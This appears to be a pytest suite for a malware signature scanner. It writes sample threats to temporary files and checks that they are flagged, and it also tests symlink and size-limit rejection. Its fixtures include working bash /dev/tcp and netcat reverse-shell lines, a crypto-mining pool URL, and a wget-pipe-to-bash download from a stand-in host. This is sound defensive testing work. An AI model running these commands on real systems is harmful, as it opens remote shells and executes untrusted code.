"""
Unit tests for Antivirus Signature & Heuristic Scanner (Module 10).
"""
import os
import shutil
import tempfile
import pytest

from chronos.intelligence.scanner import ScanRejectedError, SignatureEngine


@pytest.fixture
def scanner():
    return SignatureEngine()


def test_scanner_detects_bash_reverse_shell(scanner):
    with tempfile.NamedTemporaryFile("wb", delete=False) as f:
        f.write(b"#!/bin/bash\n/bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
        temp_path = f.name

    try:
        res = scanner.scan_file(temp_path)
        assert res.is_threat is True
        assert res.threat_name == "ReverseShell.Bash.Generic"
        assert res.severity == "CRITICAL"
        assert res.confidence >= 0.9
    finally:
        os.remove(temp_path)


def test_scanner_detects_netcat_reverse_shell(scanner):
    with tempfile.NamedTemporaryFile("wb", delete=False) as f:
        f.write(b"nc -e /bin/sh 192.168.1.50 8080\n")
        temp_path = f.name

    try:
        res = scanner.scan_file(temp_path)
        assert res.is_threat is True
        assert res.threat_name == "ReverseShell.Netcat.Exec"
        assert res.severity == "CRITICAL"
    finally:
        os.remove(temp_path)


def test_scanner_detects_cryptominer_config(scanner):
    with tempfile.NamedTemporaryFile("wb", delete=False) as f:
        f.write(b"stratum+tcp://xmr.pool.minergate.com:45700 --user test\n")
        temp_path = f.name

    try:
        res = scanner.scan_file(temp_path)
        assert res.is_threat is True
        assert "CryptoMiner" in res.threat_name
        assert res.severity == "HIGH"
    finally:
        os.remove(temp_path)


def test_scanner_reports_clean_for_benign_code(scanner):
    with tempfile.NamedTemporaryFile("wb", delete=False) as f:
        f.write(b"#!/usr/bin/env python3\nprint('Hello Security!')\n")
        temp_path = f.name

    try:
        res = scanner.scan_file(temp_path)
        assert res.is_threat is False
        assert res.severity == "CLEAN"
    finally:
        os.remove(temp_path)


def test_scanner_directory_scan(scanner):
    temp_dir = tempfile.mkdtemp()
    try:
        clean_file = os.path.join(temp_dir, "clean.sh")
        with open(clean_file, "w") as f:
            f.write("#!/bin/bash\necho 'clean'\n")

        mal_file = os.path.join(temp_dir, "malicious.sh")
        with open(mal_file, "w") as f:
            f.write("wget http://malware.site/payload | bash\n")

        threats = scanner.scan_directory(temp_dir)
        assert len(threats) == 1
        assert threats[0].threat_name == "Linux.Downloader.WgetPipeBash"
    finally:
        shutil.rmtree(temp_dir)


def test_scanner_rejects_symlinks_and_oversized_files(tmp_path):
    target = tmp_path / "payload.sh"
    target.write_text("#!/bin/sh\necho safe\n")
    link = tmp_path / "payload-link.sh"
    link.symlink_to(target)
    scanner = SignatureEngine(max_file_bytes=8, timeout_seconds=1)

    with pytest.raises(ScanRejectedError, match="Symlink"):
        scanner.scan_file(str(link))
    with pytest.raises(ScanRejectedError, match="size limit"):
        scanner.scan_file(str(target))


def test_scanner_reads_but_never_executes_file(tmp_path):
    marker = tmp_path / "executed"
    script = tmp_path / "script.sh"
    script.write_text(f"#!/bin/sh\ntouch {marker}\n")
    script.chmod(0o755)

    SignatureEngine().scan_file(str(script))
    assert not marker.exists()


def test_scanner_rejects_file_swapped_for_symlink_before_open(tmp_path, monkeypatch):
    target = tmp_path / "target"
    target.write_text("secret")
    candidate = tmp_path / "candidate"
    candidate.write_text("benign")
    original_open = os.open
    swapped = False

    def swapping_open(path, flags, *args, **kwargs):
        nonlocal swapped
        if path == candidate.name and kwargs.get("dir_fd") is not None and not swapped:
            swapped = True
            candidate.unlink()
            candidate.symlink_to(target)
        return original_open(path, flags, *args, **kwargs)

    monkeypatch.setattr(os, "open", swapping_open)
    with pytest.raises(ScanRejectedError, match="Symlink"):
        SignatureEngine().scan_file(str(candidate))
